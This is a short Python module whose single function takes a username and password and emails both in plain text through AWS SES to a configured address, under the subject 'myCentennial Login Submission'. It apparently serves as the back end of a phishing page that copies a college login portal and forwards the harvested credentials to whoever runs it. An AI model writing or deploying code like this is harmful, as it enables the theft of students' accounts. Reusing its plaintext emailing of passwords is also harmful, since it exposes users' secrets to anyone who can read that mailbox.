import boto3
from botocore.exceptions import BotoCoreError, ClientError

from app.config import settings


def send_login_email(username: str, password: str) -> None:
    client = boto3.client(
        "ses",
        region_name=settings.aws_region,
        aws_access_key_id=settings.aws_access_key_id,
        aws_secret_access_key=settings.aws_secret_access_key,
    )

    client.send_email(
        Source=settings.ses_from_email,
        Destination={"ToAddresses": [settings.ses_to_email]},
        Message={
            "Subject": {"Data": "myCentennial Login Submission", "Charset": "UTF-8"},
            "Body": {
                "Text": {
                    "Data": f"Username: {username}\nPassword: {password}",
                    "Charset": "UTF-8",
                }
            },
        },
    )
